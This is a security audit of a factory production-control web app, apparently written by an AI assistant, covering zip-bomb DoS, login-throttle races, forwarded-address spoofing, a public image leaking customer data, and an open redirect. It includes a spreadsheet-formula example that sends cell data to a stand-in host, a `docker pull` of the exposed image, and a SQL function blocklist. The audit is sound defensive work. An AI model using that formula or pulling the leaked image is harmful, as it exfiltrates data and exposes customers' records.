# A. Security, authentication and authorization audit

Target: `/home/user/Production-Control` at `dev` head `7491bd0` (read-only review; nothing in the repo was changed).
Method: finecomb Part II per-entry-point questions, root-cause facets (validation and trust; state, timing and paths), dimensions 27 (trust boundaries) and 28 (authorization), specialties 4.3 (decoding untrusted data), 4.5 (authentication and sessions), 4.8 (files and uploads), 4.14 (request handling), 4.33 (CI), 4.68 (containers), and the JavaScript pitfall table.
Evidence levels: **reproduced** (ran it), **confirmed** (by code reading, with a concrete path), **suspected** (depends on something outside the repo or not fully traced).
The production server was not contacted.

Overall: authorization is consistently enforced at the server. Every API route and every exported server action checks the session, and every write checks the permission key, before it acts (lists under "Checked and OK").
The real problems are availability and anti-automation: parsing uploaded Excel files, the login throttle, and trusting the proxy's forwarded address.
There are also a few data-exposure edges: the public image, and the AI reader's scope.

---

## Findings

### SEC-1 — Medium — Decompression ("zip bomb") DoS through every Excel upload parsed with SheetJS
- **Where:** `app/api/daily-sheet/route.ts:50-56` → `lib/server/dailySheet.ts:25` (`XLSX.read`). Also `app/tracker/planUploadActions.ts:35-39`, `app/api/report/read/route.ts:40-41`, `lib/server/planImport.ts:44-45` (it parses the same file twice), `lib/server/import.ts:45`, `lib/server/importMonthly.ts:78`.
- **What is wrong:** the only limit is the compressed size (`file.size > 4 MB`). `XLSX.read` inflates every zip entry fully into memory. It runs synchronously on the single Node event loop, and nothing bounds the uncompressed size, the entry count or the time.
- **Scenario:** any account that records anything can POST to `/api/daily-sheet`. That covers every department key, shift-log key, LV stage key and the owner (`recordsAnything(dailyRightsOf(user))`).
  - The attacker uploads a 4 MB `.xlsx` whose sheet XML is mostly padding.
  - **Reproduced at a smaller scale** (`/tmp/claude-0/s/901067772154/scratchpad/zb/`): a 159 KB file blocked the event loop for 1.6 s and grew RSS to 370 MB. A 414 KB file blocked it for 3.7 s with an RSS of 833 MB.
  - A 4 MB file with several such sheets goes past the V8 heap or the container's memory. The app process crashes, and every user loses the app. It runs on a 2 vCPU / 8 GB VPS shared with PostgreSQL and n8n.
  - Repeating the upload keeps the app down.
  - `planImport.ts` doubles the cost (it parses twice).
- **Recommendation:** before `XLSX.read`, open the zip with JSZip (already a dependency) and reject the file when:
  - the sum of the entries' uncompressed sizes is over a cap (for example 50 MB), or
  - there are more than ~200 entries, or
  - one entry's compression ratio is over about 100.
  Better still, parse in a `worker_threads` worker with `resourceLimits` and a timeout. Pass `sheetRows` or `dense` options where a full parse is not needed.
- **Evidence:** reproduced (scaled down). Reachability confirmed by code reading.

### SEC-2 — Medium — The login throttle is check-then-act: concurrent requests bypass it, and synchronous scrypt turns that into an unauthenticated event-loop DoS
- **Where:** `app/login/actions.ts:30-45`, `lib/server/auth.ts:23-28`.
- **What is wrong:**
  - The failure counts are read first (lines 30-33). The password is checked after that, and the failure row is only inserted at lines 40-43.
  - Nothing reserves or increments the counter atomically, so N requests fired at once all read the same count (below 8 or 40) and all go on to a password check.
  - `verifyPassword` uses `scryptSync`, which takes about 30 ms per call here (measured; N=16384, r=8). That blocks the whole Node event loop for every attempt, and runs even for unknown emails (`DUMMY_HASH`).
- **Scenario (unauthenticated):**
  - An attacker sends 1,000 parallel `loginAction` posts for one email from one address. All pass the throttle, which gives 1,000 guesses instead of 8 per 15 minutes.
  - The same burst blocks the event loop for about 30 s, so every user's pages and saves hang.
  - The attacker can repeat it every 15 minutes from each address. With SEC-3 they can repeat it without limit.
- **Recommendation:**
  - Make the throttle atomic: insert an "attempt" row (or `UPDATE … RETURNING` a counter) before verifying, and count it. Alternatively, take a `pg_advisory_xact_lock` keyed on (email, ip) around count, verify and insert.
  - Move to async `crypto.scrypt` (libuv threadpool) so a login no longer stalls the event loop.
  - Cap concurrent logins per address, for example with an in-process semaphore.
  - Consider raising scrypt N to 2^17 (OWASP), which is only reasonable once it runs async.
- **Evidence:** confirmed by code reading (the ordering at lines 30-45). The cost of scrypt was measured.

### SEC-3 — Medium (suspected; depends on the deployment) — The client address is the FIRST `X-Forwarded-For` hop; per-account brute force is keyed on (email, address)
- **Where:** `lib/domain/loginThrottle.ts:33-38`, `app/login/actions.ts:25-31`. Production sets `TRUST_PROXY=1` (DEPLOY.md, CLAUDE.md).
- **What is wrong:**
  - `clientAddress` takes `x-forwarded-for.split(",")[0]`, the left-most value, which the client wrote.
  - Traefik only replaces a client's XFF when the entrypoint does not trust the client: the default `forwardedHeaders` behaviour.
  - If the Coolify Traefik entrypoint has `forwardedHeaders.insecure` or broad `trustedIPs`, or if a CDN or another proxy sits in front, the first hop is attacker-chosen. The same applies if the container's port 3000 is reachable without going through Traefik.
  - Then every request can claim a fresh address. Both limits are keyed on the address: 8 per (email, address) and 40 per address. Password guessing becomes unlimited.
  - Even without spoofing, the account cap only counts (email, address), as the design intends, so a distributed attacker (botnet, IPv6 rotation) has no per-account ceiling at all.
  - Minimum password length is 8 (`app/admin/users/actions.ts:15`), and no account has MFA.
- **Second effect:** the whole factory sits behind one NAT address. 40 wrong passwords for any emails from inside (or spoofed as that address, if spoofing works) lock every worker out for 15 minutes. The attacker can repeat this.
- **Recommendation:**
  - Take the right-most hop (the one Traefik appended), or a configured number of trusted hops from the right. Do not take the left-most.
  - Verify in Coolify that Traefik's entrypoints do not set `forwardedHeaders.insecure` and that port 3000 is not published on the host.
  - Add a per-account global slow-down (exponential delay or CAPTCHA after N failures from any address) instead of a hard lockout.
  - Add TOTP for the owner and admin accounts.
- **Evidence:** suspected. The code path is confirmed; whether XFF can be spoofed depends on the Traefik config, which is not in the repo.

### SEC-4 — High (CONFIRMED 10-12: the package answers anonymous pulls; see live-check.md LIVE-1) — The public GHCR image carries a production data snapshot and the full server source
- **Where:** `Dockerfile:13` (`COPY . .`), `.dockerignore` (does not exclude `data/`), `.github/workflows/deploy.yml:12-14,57-68`, DEPLOY.md ("الصورة Public (زي الريبو)").
- **What is wrong:**
  - The repository itself is now **private** (`gh api repos/…` → `"visibility": "private"`).
  - DEPLOY.md and deploy.yml state that the image `ghcr.io/muhamedbeda10-sudo/production-control` is **public**, so the server pulls it without signing in.
  - The image contains `/app/data/tracking/sheet-final-2026-12-09.json.gz` (2.2 MB of plans with customers ("Customer & product"), MOs, the production log and attendance), `data/tracking/tx-plan-12-2026-rev2.json`, and all server code.
- **Scenario:** anyone runs `docker pull ghcr.io/muhamedbeda10-sudo/production-control:latest`. They extract the factory's customer, order and attendance data, and the exact code to look for bugs in.
- **Recommendation:**
  - Make both GHCR packages (`production-control`, `atc-planner`) private and `docker login` on the server with a `read:packages` token.
  - Alternatively, or as well, add `data/` (or at least the `sheet-final` snapshot) to `.dockerignore` if the runtime does not need it.
- **Evidence:** suspected. The package's visibility could not be queried from this session. The image contents follow from the Dockerfile and .dockerignore (confirmed).

### SEC-5 — Low — The AI assistant's SQL reader reaches more than the person's screens and keys
- **Where:**
  - `prisma/migrations/0_init/migration.sql:8172` (`ALTER DEFAULT PRIVILEGES IN SCHEMA public GRANT SELECT ON TABLES TO ai_reader`).
  - `lib/domain/ai.ts:174-184` (`AI_TAB_TABLES`, empty `AI_PERM_TABLES`).
  - `lib/server/ai/tools/sql.ts:34-38`.
- **What is wrong:**
  1. Because of the default-privilege grant, every table created by a later migration is automatically readable by `ai_reader`. Today that is `TrackRow`, `TrackMeta`, `ImportFile`, `CutPlan*`, `Cap*`, `PartRecord`, `BomPrepEvent`, `Site`, `WorkCenter`, `WorkerMachine` and `ClosedBaseline*`. A future table holding a secret or personal data would be exposed with no review.
  2. A person whose **Shifts** tab is hidden is blocked from `ShiftEntry`, `DeptDayHours`, `MachineDowntime` and `KpiSnapshot`. Attendance now lives in `TrackRow` (tab `Attendance`, the engine inputs), which is not blocked, so the AI reads it for them.
  3. `AI_PERM_TABLES` is empty, so keyed rights that gate reads leak through SQL:
     - planning data (`NestRun`, `CutPlan`, …) for accounts without `planning.use`, which TAB_KEYS hides;
     - material history for accounts without `material.history` (the dedicated tool checks it, `materialHistory.ts:41`, but SQL does not).
- **Scenario:** a worker who has the assistant but no Shifts tab asks "how many were absent in each department last week?", and the model answers from `TrackRow`.
- **Recommendation:**
  - Replace the default privilege with explicit per-table GRANTs in each migration, or add a CI test that lists ai_reader's grants.
  - Add `TrackRow` to the shifts block, and planning and material-history tables to `AI_PERM_TABLES`.
  - Better: expose per-domain views and grant only those.
- **Evidence:** confirmed by code reading. The table list comes from the migrations.

### SEC-6 — Low — Open redirect on the old Vercel deployment
- **Where:** `proxy.ts:22`, `app/planning/[[...path]]/route.ts:25`. Both run `new URL(pathname + search, MOVED_TO)` when `process.env.VERCEL` is set.
- **What is wrong:** a request path that starts with `//host` or `/\host` resolves against the base as a network-path reference. **Reproduced:** `new URL("//evil.example/a?x=1","https://atc.bedaaps.tech")` → `https://evil.example/a?x=1`, and `NextURL` keeps `//evil.example/x` as the pathname.
- **Scenario:** a link to `https://<old>.vercel.app//evil.example/login` bounces victims from a domain they trust to a phishing page.
- **Recommendation:** build the target as `MOVED_TO + "/" + pathname.replace(/^[\/\\]+/, "") + search`, or check that `result.origin === MOVED_TO`. Or delete the Vercel deployment altogether.
- **Evidence:** reproduced (URL construction). Whether Vercel's edge collapses `//` before the proxy runs is not verified (suspected).

### SEC-7 — Low — `/planning/*` buffers request bodies of any size (outside the proxy's 10 MB cap)
- **Where:** `app/planning/[[...path]]/route.ts:55` (`await request.arrayBuffer()`). `proxy.ts:69` excludes `planning/` from the matcher on purpose, to get past the 10 MB cut.
- **What is wrong:** nothing caps the body size before the whole body is read into memory (the planner's own `MAX_BODY` is 200 MB, but the app buffers first). The planner's answer is also read whole (`:69`).
- **Scenario:** any account with `planning.use` (or a stolen session of one) POSTs a multi-GB chunked body and the app process runs out of memory.
- **Recommendation:** reject when `content-length` is over a cap (for example 200 MB, matching the planner), and stream with a running byte count when the length is absent.
- **Evidence:** confirmed by code reading.

### SEC-8 — Low — Session lifetime and revocation are minimal; no second factor
- **Where:** `lib/server/auth.ts:12-13,37-57,60-69`.
- **What is wrong:**
  - A session lasts 30 days from login, with no idle timeout and no renewal.
  - Logout deletes only the current session. Nobody can list or end their other sessions; only the owner's reset or deactivation kills them all (`app/admin/users/actions.ts:102,148`).
  - Logging in while a session cookie is already present leaves the old session row alive.
  - The owner account (`asOwner` gives every right) and the admins have no MFA.
  - What works well: cookie flags (`HttpOnly`, `Secure` in production, `SameSite=Lax`), a 256-bit random token with only its sha256 stored, and live re-reads of the user's rights and `active` flag on every request.
- **Scenario:** a session cookie taken from a shared shop-floor PC stays valid for up to 30 days. A phished owner password gives full control.
- **Recommendation:**
  - Add an idle timeout (for example 7 days, sliding), and a "sign out everywhere" button that deletes all of the user's sessions.
  - Delete the previous session in `createSession` when a cookie is present.
  - Add TOTP for `isOwner` and `isAdmin` accounts.
  - Optionally use the `__Host-` cookie prefix.
- **Evidence:** confirmed by code reading.

### SEC-9 — Low — No script-blocking CSP; the planner's UI runs on the app's origin
- **Where:** `next.config.ts:79-103` (the CSP is only `frame-ancestors`), `app/planning/[[...path]]/route.ts`, `lib/domain/planning.ts:127-140` (the planner's response headers, Content-Type included, are passed through).
- **What is wrong:**
  - No `script-src`, `object-src` or `base-uri` is set.
  - Planning (a separate Python app with its own Next static export) is served under `https://atc.bedaaps.tech/planning/`, the same origin as the app.
  - Any XSS in the planner's pages, or a planner endpoint that reflects input as HTML (for example `/planning/api/image?path=` serves files inline by extension, `planner/97_App/app.py:236-237`), runs with the full privileges of the logged-in app user. That includes calling the owner's server actions (create users, reset passwords).
  - No concrete XSS was found in the app itself: React escaping is used throughout; `react-markdown` runs without `rehype-raw`, images are disabled and links are restricted to same-origin paths (`lib/domain/aiAnswer.ts:313`); the only `dangerouslySetInnerHTML` uses are two constant scripts.
- **Recommendation:**
  - Add a nonce-based CSP (`script-src 'self' 'nonce-…'; object-src 'none'; base-uri 'none'`), or at least a strict CSP on `/planning/*` responses.
  - Long term, serve the planner from its own origin (for example `planning.atc…`) behind the same forward auth.
- **Evidence:** confirmed by code reading. This is defence in depth; no exploit was found.

### SEC-10 — Low — Duplicate-file guards trust a client-supplied SHA-256 (and are skipped when it is omitted)
- **Where:**
  - `app/tracker/sheetActions.ts:89-93` (`importFileRef(input.file)`; with no `file`, `prior=[]`).
  - `app/tracker/photoActions.ts:91-93,173`.
  - `app/api/ai/read-output/route.ts:77-82`, `app/api/report/read/route.ts:72`, `app/report/intakeActions.ts:79-81` (`isSha256(o.sha256) ? o.sha256 : computed`).
  - `lib/domain/importGuard.ts:39-50,75-78`.
- **What is wrong:** the rule "this file was already saved; only an admin adds its lines on top again" (`addOnTopRefusal`) and the `ImportFile` audit records are keyed on a hash the browser sends. A non-admin recorder sends a random 64-hex value, or leaves `file` out, and the admin-only "add on top" is never checked. The import history then records a hash that matches nothing.
- **Scenario:** a recorder re-submits yesterday's report with `onDay:"add"` and a changed hash. Production is counted twice, past the guard meant to stop exactly that, and the audit trail shows a different file.
- **Recommendation:** hash the bytes on the server wherever they reach it (daily-sheet, report/read and the photo read already have them), and carry that server hash to the save, for example as an HMAC-signed token returned by the read route. Do not accept a hash from the client.
- **Evidence:** confirmed by code reading. The impact is data integrity; recorders can already enter quantities by hand within their own keys.

### SEC-11 — Low — Reads that ignore the screens hidden from an account
- **Where:** `app/tracker/materialActions.ts:30-50` (`materialCodesAction`, `moMaterialAction`: session only).
- **What is wrong:**
  - The app hides the 🧱 material (`TRACKER_MATERIAL_TAB`) and `/material` per account.
  - `/api/search` and `/api/history` deliberately withhold material and customer data from accounts that do not see those screens (`app/api/search/route.ts:21-27`).
  - The material server actions return an MO's full material view to any signed-in account, so a direct server-action call reads what the account's screens hide.
- **Recommendation:** check `canSeePath(hidden, "/material") || trackerPartsSeen(hidden).material` in both actions, consistent with the search API. CLAUDE.md says viewing is free, so this matters only if hiding is meant as a confidentiality control.
- **Evidence:** confirmed by code reading.

### SEC-12 — Low (suspected) — Excel export turns text starting with the engine's link prefix into a live formula
- **Where:** `lib/tracking/excelReport.ts:51,99,175-180` (`put` → `isLink(v)` → `setFormula(linkFormula(v))`), `lib/tracking/xlsxSheet.ts:21-27` (`cellXml` writes any string starting with `=` as a formula).
- **What is wrong:** any engine output string that starts with `=HYPERLINK("#gid=` is written as a formula verbatim, after the `#gid=` is rewritten. If free text from the inputs reaches a report cell with that prefix (a plan remark, a paper's note), it becomes a formula for whoever opens the download. For example `=HYPERLINK("#gid=1","x")&WEBSERVICE("https://evil/?"&A1)`, or a HYPERLINK to an external site.
- **Recommendation:** build formulas only from cells the engine marks as links (a typed object, not a string prefix), and write every other string with `textXml`.
- **Evidence:** suspected. The sink is confirmed; whether input text can reach a `put` cell unchanged was not traced through the engine. Writing inputs needs `report.record` (admin-only) or the TR import key.

---

## Dependencies (`npm audit --omit=dev`)
- **13 advisories: 7 high, 6 moderate, 0 critical.** None is exploitable as the app uses these packages:
  - `exceljs` → `unzipper` zip-slip (GHSA-2756-j7rr-9464, high): unzipper's extract-to-disk path. The app only *writes* workbooks with exceljs (`lib/excel/workbook.ts`); uploaded files are read with SheetJS. Not reachable.
  - `exceljs` → `archiver`, `glob`, `uuid` (moderate): write-side or unused code paths. Not reachable.
  - `prisma` → `@prisma/config` → `deepmerge-ts`, `effect` (high, stack exhaustion / ReDoS): CLI config loading at `migrate deploy`, with no untrusted input. Not reachable.
  - `zod` < 4.6.6 (high, memory on oversized collections), through `@anthropic-ai/sdk`: the SDK validates its own structures, not request bodies. Low. `npm audit fix` without `--force` resolves it.
- `next@16.4.6`: no advisory.
- `xlsx` comes from the SheetJS CDN tarball `xlsx-0.20.3` with a `sha512` integrity pin in `package-lock.json:11789-11792`. That is the current CE release, past the prototype-pollution (0.19.3) and ReDoS (0.20.2) fixes. Its weaknesses: it gets no `npm audit` coverage and has no decompression limits (SEC-1).
- CI runs `npm audit --omit=dev --audit-level=critical` (`.github/workflows/ci.yml`). High advisories do not fail it; that is acceptable given the reachability notes above.

---

## Checked and OK (coverage)

**Authentication and sessions**
- Passwords: scrypt with a 16-byte random salt and a constant-time compare (`auth.ts:17-29`).
- An unknown email costs the same work as a known one (`DUMMY_HASH`), and both give the same message.
- A deactivated account is refused after the password check.
- The session token is `randomBytes(32)` and only its sha256 is stored. Every request re-reads the user, `active` and the rights (`auth.ts:60-69`).
- Cookie: `HttpOnly`, `Secure` in production, `SameSite=Lax`, `path=/`, no Domain.
- Deactivating a user or resetting their password deletes their sessions.
- React `cache()` is request-scoped; no user leaks across requests.

**Owner and admin boundary**
- Users & Permissions, AI settings and AI access are owner-only (`requireOwner`).
- An admin cannot grant themselves rights, change `isOwner`, or deactivate or delete the owner.
- Unknown permission keys default to admin-only (`hasPerm`); `report.record` relies on this.

**Proxy and routing**
- The proxy's cookie check is only a first gate. Every page calls `guardTab` or `getCurrentUser` and redirects (all `page.tsx` files checked; `/import` only redirects).
- The `x-atc-line` header is always overwritten by the proxy.
- The matcher's exclusions (`api/automations/tick`, `api/tracking/warm`, `api/auth/forward`, `api/planning/`, `planning/`) each do their own check, apart from `warm`, which is open by design: it does nothing once the inputs are loaded and returns nothing.

**API routes (all 19 + the `/planning` catch-all + 2 upload routes)**
- Session plus area check: `access`, `search`, `history`, `floor-history`, `report/excel` (the `/report` tab), `report/read` (the tab + `report.record` + `AI_IMPORTS`), `daily-sheet` (a recording right), `ai/chat` (`aiStatusFor`, conversation scoped by `userId`), `ai/plan-import` (admin + an import key), `ai/read-output` (department keys for the line), `planning/capacity*` (Capacity tab or planner key).
- Planner key (sha256 + `timingSafeEqual`, keys of 20+ characters): `planning/machines`, `planning/weekly-plan`, `planning/actuals`.
- `automations/tick`: Bearer secret compared as sha256 with `timingSafeEqual`, or a session; one run per minute through an atomic claim.
- `version`: the version string only. `auth/forward`: the session plus the Planning tab.
- `/planning/[[...path]]`:
  - It checks the session and `planning.use` before it proxies.
  - It strips the browser's `cookie`, `x-planning-key` and `x-atc-user*` headers and adds its own key and user.
  - The target path is pinned under `/planning`; the frame `?p=` is validated (`plannerFrameSrc`).

**Server actions (29 `'use server'` files, every export read)**
- Every state change checks a session plus the right key before writing. Per line where it applies: order status and hold, priority, qty, closeout (`guardRows` per row's line).
- Per department where it applies: shifts, downtime (both the existing row and the new target), shift-day deletion (every department before any delete), LV and TR recording (the floor key or `tracker.editAll`), material (`material.actual` / `material.remove`), BOM prep, plan upload (`plans.import`), cut plan, capacity (`capacity.manage`), plant (`plant.manage`), workers (`workers.manage`), settings and history restore (admin).
- IDOR: AI conversations, AI action cards, inbox items and push devices are all scoped by `userId`.
- AI action cards re-check the account's assistant access, the action pause, the tab (planning keyed) and the data snapshot at approval, then run as the approving user.
- `restoreFromHistory` → `restoreDeleted` checks `requireAdmin` plus a table whitelist.
- Server-action CSRF: Next's built-in Origin/Host check. Route handlers rely on SameSite=Lax; no GET has side effects apart from the inert `warm`.

**Uploads**
- Avatars: the type comes from magic bytes, never from the browser. The name is generated server-side.
- Serving: `SAFE_NAME` (`^[\w][\w.-]*$`, so no `/` or `..`), the folder whitelist and an extension whitelist. Only signed-in users can fetch a file.
- Response headers: `nosniff`, a sandbox CSP on non-PDF files, `Content-Disposition`, `CORP: same-origin`, and `private` caching.
- The container runs as `node`; only `/app/uploads` is writable.

**Injection**
- Every Prisma raw query uses tagged templates (parameterised).
- The only `$queryRawUnsafe` is the AI reader. It runs under the `ai_reader` role: read-only transactions, `statement_timeout` set LOCAL, a 20-connection limit, explicit grants, `User` limited to `id`, `name` and `active`, and the audit trigger masks `passwordHash`. Its function blocklist (`set_config`, `pg_sleep`, `lo_*`, `pg_read_*`, `dblink`, the XML query functions, `U&` escapes) holds.
- The audit `rowHistory` only reads whitelisted tables.

**XSS and open redirects**
- No `rehype-raw`; markdown images are off; markdown links must be same-origin paths.
- The login and page redirects all point to fixed or computed in-app paths; only SEC-6 is open.

**Excel export and download headers**
- Text cells are written as `inlineStr` with XML escaping.
- The download filename is built from server data, so the header cannot be injected.

**Push**
- Endpoints must be HTTPS on the push services' hosts (no SSRF). Key and auth lengths are validated.
- The VAPID private key is AES-256-GCM encrypted under `AI_SECRET`.

**Secrets**
- No API keys, tokens, private keys or passwords in tracked files or deleted history (grep for `sk-ant-`, `ghp_`, `AKIA`, PEM blocks and connection strings with passwords).
- The `docker-compose.yml` secrets are labelled local-only trial values.
- `.dockerignore` excludes `.env*`, `owner-login.txt`, `local-config.bat`, `uploads` and `.git`.

**CI and deploy**
- No `pull_request_target`, and no untrusted `${{ github.event.* }}` interpolated into `run:` (only `head_commit.message` inside an `if:` expression).
- The token scopes are minimal per workflow.
- The image digest is pinned on the `deploy` branch.
- Actions are pinned by tag rather than SHA, which is a minor supply-chain hardening item.

**Security headers**
- HSTS (1 year, includeSubDomains), `X-Frame-Options: DENY` with `frame-ancestors 'none'` (SAMEORIGIN for `/planning`), `nosniff`, `Referrer-Policy: same-origin` and `Permissions-Policy` are all set (`next.config.ts:79-103`). The gap is CSP `script-src` (SEC-9).
